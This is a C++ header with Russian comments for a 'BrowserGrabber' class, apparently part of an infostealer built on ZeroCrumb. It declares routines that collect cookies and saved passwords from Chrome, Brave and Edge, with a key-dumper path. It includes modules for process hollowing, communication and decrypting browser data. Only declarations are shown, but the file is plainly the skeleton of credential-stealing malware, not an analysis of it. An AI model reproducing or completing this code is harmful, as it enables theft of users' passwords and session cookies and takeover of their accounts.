#ifndef BROWSER_GRABBER_H
#define BROWSER_GRABBER_H

#include <string>
#include <vector>
#include <windows.h>

// Подключение зависимостей ZeroCrumb
// Убедитесь, что пути корректны относительно вашего проекта
#include "../src/comm/comm.h"
#include "../src/hollowing/hollowing.h"
#include "utils/zc_utils.h" // Переименованный utils из ZeroCrumb
#include "../src/decryptor/content/content.h"
#include "../src/decryptor/content/data/queries.h"

class BrowserGrabber {
public: // <--- СДЕЛАЛИ PUBLIC
    enum BrowserType {
        Chrome = 0,
        Brave = 1,
        Edge = 2
    };

    struct BrowserConfig {
        BrowserType type;
        std::wstring exePath;
        std::string name;
        std::string cookiesPath;
        std::string passwordsPath;
    };

    static void grabAll(const std::string& basePath);

private:
    static void processBrowser(const BrowserConfig& config, const std::string& baseOutputDir, const std::wstring& keyDumperPath);
    static std::wstring getKeyDumperPath(const std::string& basePath);
};

#endif